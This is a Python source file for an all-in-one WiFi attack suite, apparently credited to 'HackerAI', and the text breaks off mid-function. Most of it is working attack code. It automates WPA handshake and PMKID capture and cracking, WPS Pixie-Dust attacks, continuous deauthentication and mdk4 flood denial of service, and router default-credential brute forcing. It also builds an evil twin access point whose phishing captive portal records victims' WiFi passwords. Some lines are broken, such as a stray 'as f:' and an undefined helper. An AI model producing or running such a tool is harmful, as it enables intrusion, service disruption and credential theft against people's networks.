#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║                    WIFITE - WiFi Pentest Suite              ║
║  All-in-One: WPA/WPA2/WPA3, WPS, PMKID, Evil Twin, DDoS    ║
║         Dictionary, Brute Force, Deauth, Captive Portal     ║
╚══════════════════════════════════════════════════════════════╝
Author: HackerAI
Usage:  sudo python3 wifite.py
"""

import os
import sys
import time
import subprocess
import threading
import signal
import re
import json
import socket
import netifaces
from datetime import datetime
from queue import Queue

# ============================================================
# GLOBALS
# ============================================================
BANNER = """
╔══════════════════════════════════════════════════════════════╗
║   ██╗    ██╗██╗███████╗██╗████████╗███████╗                ║
║   ██║    ██║██║██╔════╝██║╚══██╔══╝██╔════╝                ║
║   ██║ █╗ ██║██║█████╗  ██║   ██║   █████╗                  ║
║   ██║███╗██║██║██╔══╝  ██║   ██║   ██╔══╝                  ║
║   ╚███╔███╔╝██║██║     ██║   ██║   ███████╗                ║
║    ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝   ╚═╝   ╚══════╝                ║
║         WiFi Pentest Suite v3.0 - All Protocols             ║
╚══════════════════════════════════════════════════════════════╝
"""

INTERFACE = None
MON_INTERFACE = None
TARGET_BSSID = None
TARGET_CHANNEL = None
TARGET_ESSID = None
WORDLIST = "/usr/share/wordlists/rockyou.txt"
WORKING_DIR = "wifite_output"
STOP_FLAG = False
CAPTURED_HANDSHAKES = []
CAPTURED_PMKID = []

# Colors
R = '\033[91m'; G = '\033[92m'; Y = '\033[93m'
B = '\033[94m'; M = '\033[95m'; C = '\033[96m'
W = '\033[0m'; BOLD = '\033[1m'


# ============================================================
# UTILITY FUNCTIONS
# ============================================================
def log(msg, color=W):
    print(f"{color}[{datetime.now().strftime('%H:%M:%S')}] {msg}{W}")

def run_cmd(cmd, shell=True, timeout=60):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return r.stdout, r.stderr, r.returncode
    except subprocess.TimeoutExpired:
        return "", "TIMEOUT", -1
    except Exception as e:
        return "", str(e), -1

def check_root():
    if os.geteuid() != 0:
        print(f"{R}[!] Must run as root! Use: sudo python3 wifite.py{W}")
        sys.exit(1)

def check_deps():
    log("Checking dependencies...", C)
    deps = [
        "aircrack-ng", "airodump-ng", "aireplay-ng", "airmon-ng",
        "macchanger", "reaver", "pixiewps", "bully", "hcxdumptool",
        "hcxpcapngtool", "hashcat", "hostapd", "dnsmasq", "bettercap",
        "mdk4", "xterm"
    ]
    missing = []
    for d in deps:
        rc = os.system(f"which {d} >/dev/null 2>&1")
        if rc != 0:
            missing.append(d)
    
    if missing:
        log(f"Missing: {', '.join(missing)}. Installing...", Y)
        run_cmd(f"apt-get update -qq && apt-get install -y {' '.join(missing)} -qq", timeout=120)
        log("Dependencies installed!", G)
    else:
        log("All dependencies present!", G)

def get_interfaces():
    log("Scanning wireless interfaces...")
    out, _, _ = run_cmd("iwconfig 2>/dev/null | grep -E '^[a-zA-Z0-9]+' | awk '{print $1}'")
    interfaces = [i.strip() for i in out.split('\n') if i.strip()]
    
    if not interfaces:
        out, _, _ = run_cmd("ip link | grep -E '^[0-9]+: wl' | awk -F': ' '{print $2}'")
        interfaces = [i.strip() for i in out.split('\n') if i.strip()]
    
    return interfaces

def select_interface():
    global INTERFACE
    interfaces = get_interfaces()
    if not interfaces:
        log("No wireless interfaces found!", R)
        log("Plug in a WiFi adapter that supports monitor mode.", Y)
        sys.exit(1)
    
    print(f"\n{BOLD}Available interfaces:{W}")
    for i, iface in enumerate(interfaces, 1):
        out, _, _ = run_cmd(f"iwconfig {iface} 2>/dev/null | grep -oP 'Mode:\\K\\S+'")
        mode = out.strip() if out.strip() else "Unknown"
        print(f"  [{i}] {iface} (Mode: {mode})")
    
    try:
        sel = int(input(f"\n{B}Select interface [{W}1{len(interfaces) and f'-{len(interfaces)}' or ''}{B}]: {W}").strip() or "1")
        INTERFACE = interfaces[sel - 1]
        log(f"Selected: {INTERFACE}", G)
    except:
        INTERFACE = interfaces[0]
        log(f"Using: {INTERFACE}", Y)

def enable_monitor():
    global MON_INTERFACE
    log(f"Enabling monitor mode on {INTERFACE}...", C)
    
    # Kill interfering processes
    run_cmd("airmon-ng check kill 2>/dev/null")
    
    # Start monitor mode
    out, _, _ = run_cmd(f"airmon-ng start {INTERFACE} 2>/dev/null")
    
    # Find the monitor interface name
    out2, _, _ = run_cmd(f"iwconfig 2>/dev/null | grep -E 'Mode:Monitor' | awk '{{print $1}}'")
    mon_names = [i.strip() for i in out2.split('\n') if i.strip()]
    
    if mon_names:
        MON_INTERFACE = mon_names[0]
    else:
        # Try common naming
        for suffix in ['mon', 'mon0', f'{INTERFACE}mon']:
            if os.path.exists(f'/sys/class/net/{suffix}') or os.path.exists(f'/sys/class/net/{INTERFACE}{suffix}'):
                MON_INTERFACE = f'{INTERFACE}{suffix}' if os.path.exists(f'/sys/class/net/{INTERFACE}{suffix}') else suffix
                break
        if not MON_INTERFACE:
            MON_INTERFACE = f"{INTERFACE}mon"
    
    log(f"Monitor mode enabled: {MON_INTERFACE}", G)

def disable_monitor():
    global MON_INTERFACE
    if MON_INTERFACE:
        log("Disabling monitor mode...", C)
        run_cmd(f"airmon-ng stop {MON_INTERFACE} 2>/dev/null")
        run_cmd("systemctl restart NetworkManager 2>/dev/null")
        MON_INTERFACE = None

def scan_networks(duration=15):
    log(f"Scanning for networks on {MON_INTERFACE} ({duration}s)...", C)
    
    os.makedirs(WORKING_DIR, exist_ok=True)
    scan_file = f"{WORKING_DIR}/scan"
    
    # Start airodump scan
    proc = subprocess.Popen(
        f"airodump-ng -w {scan_file} --output-format csv {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    time.sleep(duration)
    proc.terminate()
    proc.wait()
    
    # Parse CSV
    networks = []
    csv_file = f"{scan_file}-01.csv"
    if os.path.exists(csv_file):
        with open(csv_file, 'r', errors='ignore') as f:
            lines = f.readlines()
        
        in_aps = True
        for line in lines:
            line = line.strip()
            if not line or line.startswith('BSSID'):
                continue
            if line.startswith('Station MAC'):
                break
            
            parts = [p.strip() for p in line.split(',')]
            if len(parts) >= 14:
                bssid = parts[0]
                channel = parts[3]
                enc = parts[5]
                essid = parts[13]
                pwr = parts[8]
                
                if bssid and len(bssid) == 17 and essid and essid != '':
                    networks.append({
                        'bssid': bssid.upper(),
                        'channel': channel,
                        'encryption': enc,
                        'essid': essid,
                        'power': pwr
                    })
    
    # Cleanup
    for f in os.listdir(WORKING_DIR):
        if f.startswith("scan"):
            os.remove(f"{WORKING_DIR}/{f}")
    
    return networks

def select_target(networks):
    global TARGET_BSSID, TARGET_CHANNEL, TARGET_ESSID
    
    if not networks:
        log("No networks found!", R)
        return False
    
    # Sort by signal strength
    networks.sort(key=lambda x: int(x['power']) if x['power'].strip('-').isdigit() else -100, reverse=True)
    
    print(f"\n{BOLD}Available Networks:{W}")
    print(f"{'#':<4} {'BSSID':<18} {'CH':<4} {'PWR':<5} {'ENC':<12} {'ESSID'}")
    print("-" * 70)
    
    for i, net in enumerate(networks, 1):
        enc = net['encryption'][:10] if net['encryption'] else "Open"
        essid = net['essid'][:30] if net['essid'] else "<Hidden>"
        pwr = net['power']
        print(f" [{i:<2}] {net['bssid']}  {net['channel']:<3} {pwr:<5} {enc:<12} {essid}")
    
    try:
        sel = int(input(f"\n{B}Select target (1-{len(networks)}): {W}").strip())
        target = networks[sel - 1]
        TARGET_BSSID = target['bssid']
        TARGET_CHANNEL = target['channel']
        TARGET_ESSID = target['essid']
        log(f"Target: {TARGET_ESSID} ({TARGET_BSSID}) on ch {TARGET_CHANNEL}", G)
        return True
    except:
        log("Invalid selection!", R)
        return False

def set_channel():
    log(f"Setting channel {TARGET_CHANNEL} on {MON_INTERFACE}...", C)
    run_cmd(f"iwconfig {MON_INTERFACE} channel {TARGET_CHANNEL} 2>/dev/null")

def cleanup():
    global STOP_FLAG
    STOP_FLAG = True
    disable_monitor()
    run_cmd("pkill -f airodump-ng 2>/dev/null")
    run_cmd("pkill -f aireplay-ng 2>/dev/null")
    run_cmd("pkill -f hostapd 2>/dev/null")
    run_cmd("pkill -f dnsmasq 2>/dev/null")
    run_cmd("pkill -f hcxdumptool 2>/dev/null")
    run_cmd("pkill -f mdk4 2>/dev/null")
    run_cmd("pkill -f bettercap 2>/dev/null")
    log("Cleanup complete!", G)

def signal_handler(sig, frame):
    print(f"\n{Y}[!] Interrupted! Cleaning up...{W}")
    cleanup()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)


# ============================================================
# MODULE 1: WPA/WPA2 HANDSHAKE CAPTURE + DICTIONARY ATTACK
# ============================================================
def module_handshake_capture():
    global TARGET_BSSID, TARGET_CHANNEL, TARGET_ESSID
    
    print_section("WPA/WPA2 HANDSHAKE CAPTURE & DICTIONARY CRACK")
    
    target_sel = False
    nets = scan_networks(10)
    if select_target(nets):
        target_sel = True
    
    if not target_sel:
        return
    
    set_channel()
    os.makedirs(WORKING_DIR, exist_ok=True)
    capture_file = f"{WORKING_DIR}/{TARGET_ESSID.replace(' ', '_')}_handshake"
    
    log(f"Starting capture. Will deauth to force handshake...", C)
    
    # Start airodump on target channel
    dump_proc = subprocess.Popen(
        f"airodump-ng -c {TARGET_CHANNEL} --bssid {TARGET_BSSID} -w {capture_file} {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    time.sleep(3)
    
    # Deauth attack to capture handshake
    log("Sending deauth packets to capture WPA handshake...", Y)
    deauth_proc = subprocess.Popen(
        f"aireplay-ng -0 5 -a {TARGET_BSSID} {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    # Wait for capture
    time.sleep(15)
    
    dump_proc.terminate()
    deauth_proc.terminate()
    
    # Check for handshake
    cap_file = f"{capture_file}-01.cap"
    if os.path.exists(cap_file):
        out, _, _ = run_cmd(f"aircrack-ng {cap_file} 2>/dev/null | grep -E '1 handshake|WPA'")
        if "1 handshake" in out:
            log("WPA Handshake CAPTURED!", G)
            CAPTURED_HANDSHAKES.append(cap_file)
            
            # Try dictionary attack
            if os.path.exists(WORDLIST):
                log(f"Attempting dictionary attack with rockyou.txt...", C)
                log("This may take a while...", Y)
                
                crack_out, _, _ = run_cmd(
                    f"aircrack-ng -w {WORDLIST} -b {TARGET_BSSID} {cap_file} 2>/dev/null",
                    timeout=300
                )
                
                if "KEY FOUND" in crack_out:
                    # Extract key
                    match = re.search(r'\[(.*?)\]', crack_out)
                    if match:
                        key = match.group(1)
                        log(f"KEY FOUND: {key}", G)
                        with open(f"{WORKING_DIR}/cracked.txt", "a") as f:
                            f.write(f"{TARGET_ESSID}|{TARGET_BSSID}|{key}\n")
                else:
                    log("Dictionary attack failed. Try a different wordlist.", Y)
            else:
                log(f"Wordlist not found: {WORDLIST}", R)
                log("Download rockyou: sudo gunzip /usr/share/wordlists/rockyou.txt.gz", Y)
        else:
            log("No handshake captured. AP may be idle. Try again with more deauth.", R)
            run_cmd(f"rm {cap_file} 2>/dev/null")
    else:
        log("Capture failed!", R)
    
    # Cleanup
    for f in os.listdir(WORKING_DIR):
        if f.startswith(TARGET_ESSID.replace(' ', '_')):
            if not f.endswith('.cap') and not f.endswith('.csv'):
                os.remove(f"{WORKING_DIR}/{f}")


# ============================================================
# MODULE 2: PMKID ATTACK (Clientless WPA2 cracking)
# ============================================================
def module_pmkid_attack():
    print_section("PMKID ATTACK (Client-less WPA2 cracking)")
    
    os.makedirs(WORKING_DIR, exist_ok=True)
    pmkid_file = f"{WORKING_DIR}/pmkid_capture.pcapng"
    
    log("Capturing PMKID from nearby APs (no client needed)...", C)
    log("Running hcxdumptool for 30 seconds...", Y)
    
    proc = subprocess.Popen(
        f"hcxdumptool -o {pmkid_file} -i {MON_INTERFACE} --enable_status=1 2>/dev/null",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    # Show progress
    for i in range(30, 0, -5):
        if not STOP_FLAG:
            log(f"Capturing... {i}s remaining", B)
            time.sleep(5)
    
    proc.terminate()
    proc.wait()
    
    if os.path.exists(pmkid_file) and os.path.getsize(pmkid_file) > 100:
        log("Converting PMKID to hashcat format...", C)
        hash_file = f"{WORKING_DIR}/pmkid_hash.txt"
        run_cmd(f"hcxpcapngtool -o {hash_file} -z {WORKING_DIR}/pmkid_16800 {pmkid_file} 2>/dev/null")
        
        # Check for PMKID
        if os.path.exists(f"{WORKING_DIR}/pmkid_16800"):
            with open(f"{WORKING_DIR}/pmkid_16800") as f:
                lines = f.readlines()
            if lines:
                log(f"Captured {len(lines)} PMKID hashes!", G)
                CAPTURED_PMKID = lines
                
                # Try cracking
                if os.path.exists(WORDLIST):
                    log("Cracking PMKID with hashcat (mode 16800)...", C)
                    cracked_file = f"{WORKING_DIR}/pmkid_cracked.txt"
                    run_cmd(
                        f"hashcat -m 16800 {WORKING_DIR}/pmkid_16800 {WORDLIST} --force -o {cracked_file} 2>/dev/null",
                        timeout=120
                    )
                    if os.path.exists(cracked_file) and os.path.getsize(cracked_file) > 0:
                        with open(cracked_file) as f:
                            log(f"Cracked: {f.read()}", G)
                    else:
                        log("PMKID not cracked with rockyou.", Y)
                else:
                    log("Wordlist not found. PMKID saved for later cracking.", Y)
            else:
                log("No PMKID captured. Try moving closer to AP.", Y)
        else:
            log("No PMKID hash extracted.", Y)
    else:
        log("No data captured. Check monitor mode and proximity to APs.", R)
    
    # Cleanup
    for f in os.listdir(WORKING_DIR):
        if f.endswith('.pcapng') and f != 'pmkid_capture.pcapng':
            os.remove(f"{WORKING_DIR}/{f}")


# ============================================================
# MODULE 3: WPS PIXIE-DUST ATTACK
# ============================================================
def module_wps_pin_attack():
    print_section("WPS PIXIE-DUST ATTACK")
    
    log("Scanning for WPS-enabled APs (wash)...", C)
    os.makedirs(WORKING_DIR, exist_ok=True)
    
    # Scan with wash
    out, _, _ = run_cmd(f"wash -i {MON_INTERFACE} 2>/dev/null", timeout=20)
    
    print(f"\n{BOLD}WPS-Enabled Networks:{W}")
    print(out if out else "  No WPS networks found.")
    
    # Try to find WPS targets
    wps_networks = []
    for line in out.split('\n'):
        if len(line) > 50 and ':' in line[:20]:
            parts = line.split()
            if len(parts) >= 6:
                bssid = parts[0]
                channel = parts[1]
                wps_lock = parts[3]
                essid = parts[-1] if len(parts) > 6 else "Unknown"
                wps_networks.append({'bssid': bssid, 'channel': channel, 'essid': essid, 'lock': wps_lock})
    
    if not wps_networks:
        # Manual input
        bssid = input(f"\n{B}Enter target BSSID (xx:xx:xx:xx:xx:xx): {W}").strip()
        channel = input(f"{B}Enter channel: {W}").strip()
        essid = input(f"{B}Enter ESSID (optional): {W}").strip()
        if bssid:
            wps_networks = [{'bssid': bssid, 'channel': channel, 'essid': essid or "Unknown", 'lock': 'No'}]
    
    for net in wps_networks:
        log(f"Attempting Pixie-Dust on {net['essid']} ({net['bssid']})...", Y)
        
        # Set channel
        run_cmd(f"iwconfig {MON_INTERFACE} channel {net['channel']} 2>/dev/null")
        
        # Try reaver with pixie-dust
        log("Run 1: Reaver with Pixie-Dust (-K 1)...", C)
        result, _, _ = run_cmd(
            f"reaver -i {MON_INTERFACE} -b {net['bssid']} -c {net['channel']} -vv -K 1 -S -N -L -d 2 -t 5 2>/dev/null",
            timeout=120
        )
        
        if "WPS PIN" in result or "WPA PSK" in result:
            pin_match = re.search(r'Pin:\s*(\d+)', result)
            psk_match = re.search(r'PSK:\s*"(.+?)"', result)
            if pin_match:
                log(f"WPS PIN: {pin_match.group(1)}", G)
            if psk_match:
                log(f"WPA PSK: {psk_match.group(1)}", G)
                with open(f"{WORKING_DIR}/cracked.txt", "a") as f:
                    f.write(f"{net['essid']}|{net['bssid']}|{psk_match.group(1)}\n")
        elif "pixiewps" in result or "run pixiewps" in result:
            log("Pixie-Dust partial success. Check output above.", Y)
        else:
            log(f"Pixie-Dust failed on {net['essid']}", R)
        
        time.sleep(2)


# ============================================================
# MODULE 4: DEAUTHENTICATION ATTACK
# ============================================================
def module_deauth_attack():
    print_section("DEAUTHENTICATION ATTACK (DoS)") as f:
    
    target_sel = False
    nets = scan_networks(8)
    if select_target(nets):
        target_sel = True
    
    if not target_sel:
        return
    
    set_channel()
    
    count = input(f"{B}Number of deauth packets (default 10): {W}").strip()
    count = int(count) if count.isdigit() else 10
    
    continuous = input(f"{B}Continuous mode? (y/n, default n): {W}").strip().lower() == 'y'
    
    if continuous:
        log(f"Starting CONTINUOUS deauth on {TARGET_ESSID}...", Y)
        log("Press Ctrl+C to stop.", R)
        proc = subprocess.Popen(
            f"aireplay-ng -0 0 -a {TARGET_BSSID} {MON_INTERFACE}",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        try:
            proc.wait()
        except:
            proc.terminate()
    else:
        log(f"Sending {count} deauth packets to {TARGET_ESSID}...", Y)
        run_cmd(f"aireplay-ng -0 {count} -a {TARGET_BSSID} {MON_INTERFACE} 2>/dev/null", timeout=30)
    
    log("Deauth attack complete!", G)


# ============================================================
# MODULE 5: MDK4 AMOK / DDOS ATTACK
# ============================================================
def module_ddos_attack():
    print_section("MDK4 DDOS / AMOK ATTACK")
    
    target_sel = False
    nets = scan_networks(8)
    if select_target(nets):
        target_sel = True
    
    if not target_sel:
        return
    
    print(f"\n{BOLD}Select attack type:{W}")
    print("  [1] Authentication DoS (flood with fake auths)")
    print("  [2] Deauth Flood (overwhelm with deauth)")
    print("  [3] Beacon Flood (spam fake APs)")
    print("  [4] Probe Flood (overwhelm with probe requests)")
    
    try:
        atype = int(input(f"\n{B}Select (1-4): {W}").strip())
    except:
        atype = 2
    
    attack_map = {1: "a", 2: "d", 3: "b", 4: "p"}
    mode = attack_map.get(atype, "d")
    
    log(f"Starting mdk4 {mode} attack on {TARGET_ESSID}...", Y)
    log("Press Ctrl+C to stop.", R)
    
    if mode == "b":
        # Beacon flood - no target needed
        proc = subprocess.Popen(
            f"mdk4 {MON_INTERFACE} b -c {TARGET_CHANNEL} 2>/dev/null",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    else:
        proc = subprocess.Popen(
            f"mdk4 {MON_INTERFACE} {mode} -a {TARGET_BSSID} 2>/dev/null",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    
    try:
        proc.wait()
    except:
        proc.terminate()
    
    log("DDoS attack stopped.", G)


# ============================================================
# MODULE 6: EVIL TWIN ATTACK
# ============================================================
def module_evil_twin():
    print_section("EVIL TWIN ATTACK WITH CAPTIVE PORTAL")
    
    target_sel = False
    nets = scan_networks(8)
    if select_target(nets):
        target_sel = True
    
    if not target_sel:
        return
    
    # Config files
    os.makedirs(WORKING_DIR, exist_ok=True)
    hostapd_conf = f"{WORKING_DIR}/hostapd.conf"
    dnsmasq_conf = f"{WORKING_DIR}/dnsmasq.conf"
    portal_dir = f"{WORKING_DIR}/captive_portal"
    os.makedirs(portal_dir, exist_ok=True)
    
    # Create hostapd config
    with open(hostapd_conf, 'w') as f:
        f.write(f"""interface={MON_INTERFACE}
driver=nl80211
ssid={TARGET_ESSID}
hw_mode=g
channel={TARGET_CHANNEL}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=wifitest123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
""")
    
    # Create dnsmasq config
    with open(dnsmasq_conf, 'w') as f:
        f.write(f"""interface={MON_INTERFACE}
dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
address=/#/192.168.1.1
""")
    
    # Create captive portal HTML
    portal_html = f"""<!DOCTYPE html>
<html><head><title>WiFi Login</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{{margin:0;padding:0;box-sizing:border-box;font-family:Arial,sans-serif}}
body{{background:linear-gradient(135deg,#667eea,#764ba2);min-height:100vh;display:flex;align-items:center;justify-content:center}}
.box{{background:white;padding:40px;border-radius:20px;box-shadow:0 20px 60px rgba(0,0,0,0.3);width:90%;max-width:400px}}
.box h2{{text-align:center;color:#333;margin-bottom:30px}}
.box h2 img{{width:60px;height:60px;margin-bottom:10px}}
.wifi-icon{{font-size:50px;text-align:center;color:#667eea;margin-bottom:10px}}
input{{width:100%;padding:15px;margin:10px 0;border:2px solid #ddd;border-radius:10px;font-size:16px}}
input:focus{{border-color:#667eea;outline:none}}
button{{width:100%;padding:15px;background:linear-gradient(135deg,#667eea,#764ba2);color:white;border:none;border-radius:10px;font-size:18px;cursor:pointer;margin-top:10px}}
button:hover{{opacity:0.9}}
.error{{color:red;text-align:center;display:none;margin-top:10px}}
.footer{{text-align:center;margin-top:20px;font-size:12px;color:#999}}
</style></head><body>
<div class="box">
<div class="wifi-icon">📶</div>
<h2>Network: {TARGET_ESSID}<br><small>Firmware Update Required</small></h2>
<form method="POST" action="/login">
<input type="password" name="password" placeholder="Enter WiFi Password" required>
<button type="submit">Connect</button>
</form>
<div class="error" id="error">Wrong password. Try again.</div>
<div class="footer">This network requires authentication</div>
</div>
<script>
if(window.location.href.indexOf('?error')>-1){{document.getElementById('error').style.display='block'}}
</script>
</body></html>"""
    
    with open(f"{portal_dir}/index.html", 'w') as f:
        f.write(portal_html)
    
    # Create credential capture script
    portal_server = f"""#!/usr/bin/env python3
import http.server, os, urllib.parse, sys

CREDS_FILE = "{WORKING_DIR}/captured_creds.txt"
HTML_FILE = "{portal_dir}/index.html"

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/login':
            self.send_response(301)
            self.send_header('Location', '/')
            self.end_headers()
            return
        with open(HTML_FILE, 'rb') as f:
            content = f.read()
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(content)
    
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length).decode()
        params = urllib.parse.parse_qs(body)
        pwd = params.get('password', [''])[0]
        with open(CREDS_FILE, 'a') as f:
            f.write(f"Network: {TARGET_ESSID} | Password: {{pwd}} | {{__import__('datetime').datetime.now()}}\\n")
        print(f"\\033[92m[!] CAPTURED: {{pwd}}\\033[0m")
        sys.stdout.flush()
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(b'<html><body><h2>Connecting...</h2><p>Please wait.</p></body></html>')
        time.sleep(3)
    
    def log_message(self, format, *args):
        pass

import time
http.server.HTTPServer(('0.0.0.0', 80), Handler).serve_forever()
"""
    
    with open(f"{portal_dir}/server.py", 'w') as f:
        f.write(portal_server)
    
    # Configure interface for AP mode
    log("Setting up Evil Twin AP...", C)
    run_cmd(f"ifconfig {MON_INTERFACE} down")
    run_cmd(f"macchanger -r {MON_INTERFACE} 2>/dev/null")
    run_cmd(f"ifconfig {MON_INTERFACE} 192.168.1.1 netmask 255.255.255.0 up")
    
    # Start services
    log("Starting hostapd (fake AP)...", Y)
    hostapd_proc = subprocess.Popen(
        f"hostapd {hostapd_conf} 2>/dev/null",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    time.sleep(3)
    
    log("Starting dnsmasq (DHCP/DNS)...", Y)
    dnsmasq_proc = subprocess.Popen(
        f"dnsmasq -C {dnsmasq_conf} --no-daemon 2>/dev/null",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    time.sleep(2)
    
    # Start captive portal
    log("Starting captive portal server...", Y)
    log(f"Credentials saved to: {WORKING_DIR}/captured_creds.txt", G)
    log("Evil Twin is LIVE! Press Ctrl+C to stop.", R)
    
    # Also deauth original AP to force clients to our fake
    log("Deauthing original AP to push clients to Evil Twin...", Y)
    deauth_proc = subprocess.Popen(
        f"aireplay-ng -0 0 -a {TARGET_BSSID} {MON_INTERFACE} 2>/dev/null",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    
    try:
        # Run captive portal server
        subprocess.run(
            f"python3 {portal_dir}/server.py 2>/dev/null",
            shell=True, timeout=None
        )
    except KeyboardInterrupt:
        pass
    except:
        pass
    
    # Cleanup
    deauth_proc.terminate()
    hostapd_proc.terminate()
    dnsmasq_proc.terminate()
    
    run_cmd("pkill -f hostapd 2>/dev/null")
    run_cmd("pkill -f dnsmasq 2>/dev/null")
    run_cmd("pkill -f server.py 2>/dev/null")
    
    # Check for captured credentials
    if os.path.exists(f"{WORKING_DIR}/captured_creds.txt"):
        with open(f"{WORKING_DIR}/captured_creds.txt") as f:
            creds = f.read()
        if creds.strip():
            log(f"Captured credentials:\n{creds}", G)
    
    log("Evil Twin attack stopped.", G)


# ============================================================
# MODULE 7: WPA3 DRAGONBLOOD / DOWNGRADE ATTACK
# ============================================================
def module_wpa3_attack():
    print_section("WPA3 DRAGONBLOOD / DOWNGRADE ATTACK")
    
    log("Scanning for WPA3 transition mode networks...", C)
    
    # Use bettercap for WPA3 detection
    bettercap_cmd = f"""
echo 'wifi.recon on
sleep 5
wifi.show
q' | bettercap -eval -iface {MON_INTERFACE} 2>/dev/null
"""
    
    out, _, _ = run_cmd(bettercap_cmd, timeout=15)
    
    print(out)
    
    log("WPA3 Attack Options:", C)
    print("  1. Downgrade WPA3-Transition to WPA2 (Dragonblood)")
    print("  2. Dictionary attack captured WPA3 handshake")
    print("  3. SAE timing attack (Dragonblood)")
    
    choice = input(f"\n{B}Select: {W}").strip()
    
    if choice == "1":
        essid = input(f"{B}Target ESSID: {W}").strip()
        bssid = input(f"{B}Target BSSID: {W}").strip()
        channel = input(f"{B}Channel: {W}").strip()
        
        log("Setting up WPA2 rogue AP for downgrade attack...", C)
        
        conf = f"{WORKING_DIR}/wpa3_downgrade.conf"
        with open(conf, 'w') as f:
            f.write(f"""interface={MON_INTERFACE}
driver=nl80211
ssid={essid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
wpa=2
wpa_passphrase=downgradetest
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
""")
        
        run_cmd(f"ifconfig {MON_INTERFACE} down")
        run_cmd(f"macchanger -r {MON_INTERFACE} 2>/dev/null")
        run_cmd(f"ifconfig {MON_INTERFACE} up")
        
        log("Starting fake WPA2 AP for downgrade...", Y)
        proc = subprocess.Popen(
            f"hostapd {conf} 2>/dev/null",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        
        log("Deauthing original WPA3 AP...", Y)
        run_cmd(f"aireplay-ng -0 5 -a {bssid} {MON_INTERFACE} 2>/dev/null")
        
        log("Waiting for WPA2 handshake capture...", Y)
        time.sleep(10)
        
        proc.terminate()
        log("Downgrade attack complete. Check captured handshakes.", G)
    
    elif choice == "2":
        hash_file = input(f"{B}Path to hash file: {W}").strip()
        if os.path.exists(hash_file):
            log("Running hashcat on WPA3 hash...", C)
            run_cmd(f"hashcat -m 22000 {hash_file} {WORDLIST} --force 2>/dev/null", timeout=120)
    
    log("WPA3 attack complete.", G)


# ============================================================
# MODULE 8: BETTERCAP AUTO PWN
# ============================================================
def module_bettercap():
    print_section("BETTERTCAP - AUTO WIFI PWN")
    
    log("Starting bettercap WiFi auto-pwn...", C)
    log("This will automatically capture handshakes and PMKID.", Y)
    
    cmd = f"""
echo '
set wifi.interface {MON_INTERFACE}
set wifi.source.file {WORKING_DIR}/bettercap_source.cap
wifi.recon on
sleep 10
wifi.show
wifi.assoc all
sleep 20
q
' | bettercap -eval -iface {MON_INTERFACE} 2>/dev/null
"""
    
    out, _, _ = run_cmd(cmd, timeout=60)
    print(out)
    
    # Check for captured hashes
    out2, _, _ = run_cmd(f"ls -la {WORKING_DIR}/*.pcap 2>/dev/null; ls -la {WORKING_DIR}/*.cap 2>/dev/null")
    if out2:
        log("Bettercap capture files:", G)
        print(out2)
    
    log("Bettercap attack complete.", G)


# ============================================================
# MODULE 9: DEFAULT CREDENTIAL EXPLOIT
# ============================================================
def module_default_creds():
    print_section("DEFAULT CREDENTIAL EXPLOIT")
    
    log("Common router default credentials:", C)
    
    default_creds = {
        "TP-Link": [("admin", "admin"), ("admin", "password")],
        "D-Link": [("admin", "admin"), ("admin", ""), ("Admin", "Admin")],
        "Linksys": [("admin", "admin"), ("admin", "password"), ("admin", "linksys")],
        "Netgear": [("admin", "password"), ("admin", "1234"), ("admin", "netgear")],
        "Huawei": [("admin", "admin"), ("admin", "@Huawei")],
        "ZTE": [("admin", "admin"), ("admin", "ZTE"), ("admin", "password")],
        "Cisco": [("cisco", "cisco"), ("admin", "cisco")],
        "MikroTik": [("admin", ""), ("admin", "admin")],
        "Asus": [("admin", "admin"), ("admin", "password")],
        "Ubiquiti": [("ubnt", "ubnt"), ("admin", "ubnt")],
        "Xiaomi": [("admin", "admin"), ("admin", "password")],
        "Tenda": [("admin", "admin"), ("admin", "guest")],
        "Mercury": [("admin", "admin"), ("admin", "mercury")],
    }
    
    for brand, creds in sorted(default_creds.items()):
        for user, pw in creds:
            print(f"  {brand:15} -> {user}:{pw}")
    
    # Try to find router IP and test
    gateway = None
    try:
        gateways = netifaces.gateways()
        gateway = gateways['default'][netifaces.AF_INET][0]
        log(f"Network gateway: {gateway}", B)
        
        test = input(f"{B}Try default creds against {gateway}? (y/n): {W}").strip().lower() == 'y'
        if test:
            log("Testing HTTP basic auth on gateway...", C)
            for brand, creds in sorted(default_creds.items()):
                for user, pw in creds:
                    try:
                        import requests
                        r = requests.get(f"http://{gateway}", auth=(user, pw), timeout=3, verify=False)
                        if r.status_code == 200:
